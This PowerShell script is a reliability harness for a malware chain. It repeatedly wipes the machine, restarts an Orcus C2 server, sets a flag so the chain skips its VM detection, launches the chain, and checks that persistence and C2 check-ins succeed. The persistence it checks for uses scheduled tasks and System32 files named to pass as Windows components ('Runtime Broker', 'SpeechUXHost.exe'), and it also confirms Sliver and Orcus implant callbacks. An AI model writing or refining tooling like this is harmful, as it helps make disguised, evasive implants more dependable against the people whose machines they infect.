# run_n_times.ps1 - wipe, install, verify, repeat. Prints one row per run.
#
#   powershell -File tools\run_n_times.ps1 -Runs 6
param([int]$Runs = 6)

$results = @()
for ($i = 1; $i -le $Runs; $i++) {
    # clean slate
    $w = Start-Process powershell -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File',
        (Join-Path $PSScriptRoot 'wipe_chain.ps1') -Verb RunAs -PassThru -WindowStyle Hidden
    $w | Wait-Process -Timeout 120

    # Fresh C2 state: an uncleanly killed client leaves a stale session the
    # server only reaps on its own schedule - restart so each run starts clean.
    wsl -d Ubuntu -u root -- bash -lc "systemctl restart orcus-c2" | Out-Null

    # VM skip flag (this PC runs VMware tooling)
    $f = Start-Process powershell -ArgumentList '-NoProfile','-Command',
        'New-Item -ItemType File -Force C:\Windows\rbh.flag | Out-Null' -Verb RunAs -PassThru -WindowStyle Hidden
    $f | Wait-Process -Timeout 60

    # launch with the current token
    $beforeOrcus = [int](wsl -d Ubuntu -u root -- bash -lc "journalctl -u orcus-c2 --no-pager | grep -c 'Welcome'")
    $start = (Get-Date).ToUniversalTime().ToString('yyyy-MM-dd HH:mm:ss')
    & (Join-Path $PSScriptRoot 'rbh-run.ps1') -WorkDir (Join-Path $env:TEMP "rbh-run") | Out-Null

    $tasks = $false
    $files = $false
    $sliver = $false
    $orcus = $false
    $triggered = $false
    for ($t = 0; $t -lt 30; $t++) {
        Start-Sleep -Seconds 3
        if (-not $tasks) {
            $tasks = @(Get-ScheduledTask -TaskName 'Runtime Broker', 'Microsoft Speech UX' -ErrorAction SilentlyContinue).Count -eq 2
        }
        if (-not $files) {
            $files = @(Get-ChildItem 'C:\Windows\System32\RuntimeBrokerHost.*', 'C:\Windows\SysWOW64\SpeechUXHost.exe' -ErrorAction SilentlyContinue).Count -eq 3
        }
        if ($tasks -and $files -and -not $triggered) {
            Start-ScheduledTask -TaskName 'Microsoft Speech UX' -ErrorAction SilentlyContinue
            $triggered = $true
        }
        if (-not $sliver) {
            # an established implant connection on the sliver C2 port; the
            # session log line only appears on the first check-in of an implant
            $open = [int](wsl -d Ubuntu -u root -- bash -lc "ss -tn state established | grep -c ':8888 '")
            $sliver = $open -gt 0
        }
        if (-not $orcus) {
            $nowOrcus = [int](wsl -d Ubuntu -u root -- bash -lc "journalctl -u orcus-c2 --no-pager | grep -c 'Welcome'")
            $orcus = $nowOrcus -gt $beforeOrcus
        }
        if ($tasks -and $files -and $sliver -and $orcus) { break }
    }
    $results += [pscustomobject]@{ Run = $i; Tasks = $tasks; Files = $files; Sliver = $sliver; Orcus = $orcus }
    "{0}: tasks={1} files={2} sliver={3} orcus={4}" -f $i, $tasks, $files, $sliver, $orcus
}
''
$pass = @($results | Where-Object { $_.Tasks -and $_.Files -and $_.Sliver -and $_.Orcus }).Count
"passed $pass / $Runs"
